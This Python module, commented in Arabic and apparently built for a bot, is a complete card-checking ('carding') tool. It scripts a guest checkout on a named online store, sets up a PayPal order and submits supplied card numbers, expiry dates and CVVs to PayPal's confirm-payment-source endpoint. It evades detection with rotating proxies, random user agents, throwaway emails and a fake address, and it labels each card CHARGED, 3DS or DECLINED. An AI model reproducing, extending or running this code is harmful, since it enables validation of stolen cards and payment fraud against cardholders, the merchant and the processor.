"""paypal_direct.py — بوابة PayPal Direct (alternateuniverseelvis.my-online.store).
نسخة نظيفة للبوت من الكود الأصلي.
ترجع dict موحد: {status, card, message, elapsed, proxy, site}
"""
import asyncio
import base64
import random
import re
import time
from typing import Optional

import requests
import urllib3

try:
    from user_agent import generate_user_agent
    HAS_UA = True
except ImportError:
    HAS_UA = False

urllib3.disable_warnings()

SITE = "alternateuniverseelvis.my-online.store"
STORE_ID = 933672
PRODUCT_ID = 87783861
MERCHANT = "ZBZBWX9QYX38Y"


def _gen_ua():
    if HAS_UA:
        try:
            return generate_user_agent()
        except Exception:
            pass
    return ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36")


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع dict {cc, mm, yy, cvv} أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


def _get_order_id(response) -> Optional[str]:
    """يستخرج order_id من رد setupPayPalOrder."""
    try:
        data = response.json()
        if isinstance(data, str):
            return data
        if isinstance(data, dict):
            for key in ("orderId", "id", "order_id", "orderID", "payment_id"):
                if key in data:
                    return str(data[key])
            if len(data) == 1:
                return str(list(data.values())[0])
        return None
    except Exception:
        txt = (response.text or "").strip()
        return txt if txt else None


class PayPalDirect:
    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._sync_check, cc, mm, yy, cvv, proxy, log),
                timeout=120.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (120s)",
                "price": None,
                "order": None,
                "elapsed": 120,
                "proxy": proxy or "direct",
                "site": SITE,
            }

    def _sync_check(self, cc, mm, yy, cvv, proxy, log):
        t0 = time.time()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": SITE,
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        if len(yy) == 2:
            yy_short = yy
        else:
            yy_short = yy[2:] if yy.startswith("20") else yy[-2:]

        ua = _gen_ua()
        s = requests.Session()
        s.verify = False
        if proxy:
            if proxy.startswith("http://") or proxy.startswith("https://"):
                s.proxies = {"http": proxy, "https": proxy}
            elif proxy.count(":") == 3:
                ip, port, u, p = proxy.split(":")
                purl = f"http://{u}:{p}@{ip}:{port}"
                s.proxies = {"http": purl, "https": purl}
            else:
                s.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}

        s.headers.update({
            "user-agent": ua,
            "accept-language": "en-US,en;q=0.9",
        })

        try:
            # 1) صفحة المنتج
            s.get(f"https://{SITE}/product/spinout", timeout=20, verify=False)
            session_id = s.cookies.get("fwsId")
            if not session_id:
                result["message"] = "فشل جلب session_id (fwsId)"
                result["elapsed"] = int(time.time() - t0)
                return result
            _log(f"session: {session_id[:20]}...")

            # 2) إضافة للسلة
            post_headers = {
                "accept": "application/json, text/javascript, */*; q=0.01",
                "content-type": "application/json; charset=UTF-8",
                "origin": f"https://{SITE}",
                "referer": f"https://{SITE}/product/spinout",
                "x-requested-with": "XMLHttpRequest",
            }
            add_data = {
                "session": session_id,
                "storeId": STORE_ID,
                "qty": 1,
                "productId": PRODUCT_ID,
                "variantId": "",
                "options": [],
            }
            r2 = s.post(f"https://{SITE}/CartService.svc/AddtoBasketv2",
                        headers=post_headers, json=add_data,
                        timeout=20, verify=False)
            m = re.search(r'"cartId"\s*:\s*"([^"]+)"', str(r2.json()))
            if not m:
                result["message"] = "فشل الحصول على cartId"
                result["elapsed"] = int(time.time() - t0)
                return result
            cart_id = m.group(1)
            _log(f"cart: {cart_id[:20]}...")

            # 3) AddCartLog
            s.get(f"https://{SITE}/CartService.svc/AddCartLog",
                  timeout=20, verify=False)
            fws_id = s.cookies.get("fwsId") or session_id

            log_data = {
                "session": fws_id,
                "cartId": cart_id,
                "storeId": STORE_ID,
                "errorlevel": 0,
                "msg": "GuestCheckout()",
            }
            r3 = s.post(f"https://{SITE}/CartService.svc/AddCartLog",
                        headers=post_headers, json=log_data,
                        timeout=20, verify=False)
            try:
                storeid = r3.json()["storeId"]
            except (KeyError, ValueError):
                result["message"] = "فشل الحصول على storeId"
                result["elapsed"] = int(time.time() - t0)
                return result

            # 4) GuestCheckoutV2
            email = f"{''.join(random.choices('abcdefghijklmnop', k=10))}@gmail.com"
            params = {
                "shopkeeper": storeid,
                "sessionid": session_id,
                "email": email,
            }
            s.get(f"https://{SITE}/CartService.svc/GuestCheckoutV2",
                  params=params, timeout=20, verify=False)

            # 5) AddAddress
            addr_params = {
                "shopkeeper": storeid,
                "address_type": "1",
                "company": "",
                "forename": "John",
                "surname": "Smith",
                "add1": "New york new states 1000",
                "add2": "",
                "city": "New york",
                "county": "New York",
                "pcode": "10080",
                "telephone": "012434816444",
                "mobile": "",
                "regionid": "75",
                "countryid": "226",
                "email": email,
                "sessionid": session_id,
                "_": str(int(time.time() * 1000)),
            }
            s.get(f"https://{SITE}/CartService.svc/AddAddress",
                  params=addr_params, timeout=20, verify=False)

            # 6) AddCartLog — PPCPCARD
            ppcp_data = {
                "session": session_id,
                "cartId": cart_id,
                "storeId": storeid,
                "errorlevel": 0,
                "msg": ('PPCPCARD:{"niceType":"Mastercard","type":"master-card",'
                        '"code":{"name":"CVC","size":3}}'),
            }
            s.post(f"https://{SITE}/CartService.svc/AddCartLog",
                   headers=post_headers, json=ppcp_data,
                   timeout=20, verify=False)

            # 7) setupPayPalOrder
            order_data = {
                "request": {
                    "shopkeeper": STORE_ID,
                    "cartId": cart_id,
                    "instructions": "",
                    "wheredidyouhear": -1,
                    "ip": "78.161.137.95",
                    "sessionid": session_id,
                    "currency": "usd",
                    "merchant": MERCHANT,
                    "checkoutSource": "PPCPCARD",
                },
            }
            r_setup = s.post(f"https://{SITE}/CartService.svc/setupPayPalOrder",
                             headers={
                                 "accept": "*/*",
                                 "content-type": "application/json",
                                 "origin": f"https://{SITE}",
                                 "referer": f"https://{SITE}/checkout/{session_id}",
                             },
                             json=order_data,
                             timeout=20, verify=False)
            order_id = _get_order_id(r_setup)
            if not order_id:
                result["message"] = "فشل جلب order_id من PayPal setup"
                result["elapsed"] = int(time.time() - t0)
                return result
            _log(f"order: {order_id}")

            # 8) صفحة checkout (لجلب access token)
            r_checkout = s.get(f"https://{SITE}/checkout/{session_id}",
                               timeout=20, verify=False)
            m = re.search(r"data-client-token=['\"]([^'\"]+)['\"]",
                          r_checkout.text)
            if not m:
                result["message"] = "فشل جلب client-token"
                result["elapsed"] = int(time.time() - t0)
                return result
            enc = base64.b64decode(m.group(1)).decode("utf-8")
            tok_m = re.search(r'"accessToken":"(.*?)"', enc)
            if not tok_m:
                result["message"] = "فشل استخراج access token"
                result["elapsed"] = int(time.time() - t0)
                return result
            access_token = tok_m.group(1)

            # 9) PayPal confirm-payment-source (الفحص الفعلي)
            pp_headers = {
                "authority": "cors.api.paypal.com",
                "accept": "*/*",
                "authorization": f"Bearer {access_token}",
                "braintree-sdk-version": "3.32.0-payments-sdk-dev",
                "content-type": "application/json",
                "origin": "https://assets.braintreegateway.com",
                "paypal-client-metadata-id": "3d8b036ea47a33910533ec19922137f7",
                "referer": "https://assets.braintreegateway.com/",
                "user-agent": ua,
            }
            pp_data = {
                "payment_source": {
                    "card": {
                        "number": cc,
                        "expiry": f"20{yy_short}-{mm}",
                        "security_code": cvv,
                        "attributes": {
                            "verification": {"method": "SCA_ALWAYS"},
                        },
                    },
                },
                "application_context": {"vault": False},
            }
            r_final = s.post(
                f"https://cors.api.paypal.com/v2/checkout/orders/{order_id}/confirm-payment-source",
                headers=pp_headers, json=pp_data,
                timeout=30, verify=False)

            text = r_final.text or ""
            _log(f"paypal: {text[:300]}")

            # 10) تصنيف النتيجة
            try:
                data = r_final.json()
            except Exception:
                data = {}

            status_field = (data.get("status") or "").upper()

            if status_field in ("COMPLETED", "APPROVED") or '"status":"COMPLETED"' in text:
                result["status"] = "CHARGED"
                result["message"] = "COMPLETED"
                result["order"] = order_id
                result["elapsed"] = int(time.time() - t0)
                return result

            if "PAYER_ACTION_REQUIRED" in text or "requires_action" in text.lower():
                result["status"] = "3DS"
                result["message"] = "PAYER_ACTION_REQUIRED"
                result["elapsed"] = int(time.time() - t0)
                return result

            if "INSTRUMENT_DECLINED" in text:
                result["status"] = "DECLINED"
                result["message"] = "INSTRUMENT_DECLINED"
                result["elapsed"] = int(time.time() - t0)
                return result

            if "INSUFFICIENT_FUNDS" in text:
                result["status"] = "DECLINED"
                result["message"] = "INSUFFICIENT_FUNDS"
                result["elapsed"] = int(time.time() - t0)
                return result

            # استخراج رسالة الخطأ
            try:
                details = data.get("details") or []
                if details:
                    issue = details[0].get("issue") or details[0].get("description") or "DECLINED"
                    result["message"] = str(issue)
                else:
                    result["message"] = data.get("message") or "DECLINED"
            except Exception:
                result["message"] = "DECLINED"

            result["status"] = "DECLINED"
            result["elapsed"] = int(time.time() - t0)
            return result

        except requests.Timeout:
            result["message"] = "مهلة"
        except requests.ConnectionError:
            result["message"] = "فشل الاتصال"
        except requests.ProxyError:
            result["message"] = "خطأ بروكسي"
        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}"

        result["elapsed"] = int(time.time() - t0)
        return result
